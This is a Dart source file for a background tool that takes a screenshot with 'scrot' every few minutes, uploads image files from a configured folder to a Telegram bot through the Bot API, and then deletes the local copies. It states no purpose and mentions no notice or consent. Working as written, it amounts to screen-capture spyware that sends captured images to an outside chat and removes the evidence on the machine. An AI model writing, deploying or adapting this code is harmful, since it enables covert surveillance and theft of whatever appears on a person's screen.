// ignore: depend_on_referenced_packages
import 'dart:async';
import 'package:emz/config.dart';
import 'package:http/http.dart' as http;
import 'package:shell/shell.dart';
import 'dart:io';

class Processor {
  static final shell = Shell(); 
  static final String _botToken = dotEnv['TELEGRAM_BOT_TOKEN'] ?? '';
  static final String _chatId = dotEnv['TELEGRAM_CHAT_ID'] ?? '';
  static final String readFrom = dotEnv['READ_FROM'] ?? './';
  static final String periodToScreen = dotEnv['PERIOD_TO_SCREEN'] ?? '5';

  static Future<void> start() async {    
    Timer.periodic(Duration(minutes: int.parse(periodToScreen)), (timer) async {
      await _takeScreenShoot();
      await _readFiles(readFrom);
    });
  }

  static Future<void> _takeScreenShoot() async {      
    await shell.run('scrot');    
  }

  static Future<void> _readFiles(String path) async {
    final directory = Directory(path);
    if (!await directory.exists()) {
      print('Directory not found: $path');
      return;
    }

    final files = directory.listSync();
    for (final file in files) {
      if (file is File) {
        final extension = file.path.toLowerCase().split('.').last;
        if (['png', 'jpg', 'jpeg'].contains(extension)) {
          await _sendFiles(file.path);
          await file.delete();
        }
      }
    }
  }


static Future<void> _sendFiles(String path) async {
  final uri = Uri.parse(
    'https://api.telegram.org/bot$_botToken/sendDocument',
  );

  final file = File(path);
  if (!await file.exists()) {
    print('File not found: $path');
    return;
  }

  final request = http.MultipartRequest('POST', uri)
    ..fields['chat_id'] = _chatId
    ..files.add(
      await http.MultipartFile.fromPath(
        'document',
        file.path,
      ),
    );

  final response = await request.send();

  if (response.statusCode == 200) {
    print('File sent successfully');
  } else {
    final body = await response.stream.bytesToString();
    print('Failed to send file: ${response.statusCode} - $body');
  }
}
}